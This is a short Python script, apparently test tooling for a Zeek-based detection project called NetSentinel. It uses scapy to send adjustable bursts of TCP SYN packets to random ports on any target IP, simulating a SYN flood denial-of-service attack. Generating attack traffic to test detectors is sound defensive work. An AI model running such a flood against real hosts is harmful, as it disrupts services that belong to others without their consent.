#!/usr/bin/env python3
"""
NetSentinel — SYN Flood Attack Simulation
==========================================
Sends a burst of TCP SYN packets to the target IP on random ports,
simulating a SYN flood denial-of-service attack.

This script must be run with sudo (requires raw socket access).

Usage:
    sudo python scripts/attack_syn_flood.py <target_ip> [--count 500] [--rate 100]
"""

import argparse
import random
import time
import sys

try:
    from scapy.all import IP, TCP, send, conf
except ImportError:
    print("❌ scapy is required. Install with: pip install scapy")
    sys.exit(1)


def syn_flood(target_ip: str, count: int = 500, rate: int = 100):
    """
    Send SYN packets to random ports on the target.

    Args:
        target_ip: Target IP address
        count: Number of SYN packets to send
        rate: Packets per second (approximate)
    """
    # Suppress scapy verbose output
    conf.verb = 0

    print("=" * 60)
    print("  🌊 SYN Flood Attack Simulation")
    print("=" * 60)
    print(f"  Target:     {target_ip}")
    print(f"  Packets:    {count}")
    print(f"  Rate:       ~{rate} packets/sec")
    print("=" * 60)
    print()

    delay = 1.0 / rate if rate > 0 else 0
    sent = 0
    start_time = time.time()

    try:
        for i in range(count):
            # Random source port and target port
            src_port = random.randint(1024, 65535)
            dst_port = random.randint(1, 1024)

            # Craft SYN packet
            packet = IP(dst=target_ip) / TCP(
                sport=src_port,
                dport=dst_port,
                flags="S",  # SYN flag
                seq=random.randint(0, 2**32 - 1),
            )

            send(packet)
            sent += 1

            # Progress update every 50 packets
            if sent % 50 == 0:
                elapsed = time.time() - start_time
                actual_rate = sent / elapsed if elapsed > 0 else 0
                print(f"  📡 Sent {sent}/{count} packets ({actual_rate:.0f} pkt/s)")

            # Rate limiting
            if delay > 0:
                time.sleep(delay)

    except KeyboardInterrupt:
        print(f"\n  ⚠️  Interrupted after {sent} packets")

    elapsed = time.time() - start_time
    print()
    print("=" * 60)
    print(f"  ✅ SYN Flood complete!")
    print(f"  📊 Sent: {sent} packets in {elapsed:.1f}s")
    print(f"  ⚡ Rate: {sent / elapsed:.0f} packets/sec")
    print("=" * 60)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="SYN Flood Attack Simulation")
    parser.add_argument("target", help="Target IP address")
    parser.add_argument("--count", type=int, default=500, help="Number of SYN packets (default: 500)")
    parser.add_argument("--rate", type=int, default=100, help="Packets per second (default: 100)")
    args = parser.parse_args()

    if args.target in ("127.0.0.1", "localhost"):
        print("⚠️  Loopback target won't be seen by Zeek on en0!")
        sys.exit(1)

    syn_flood(args.target, args.count, args.rate)
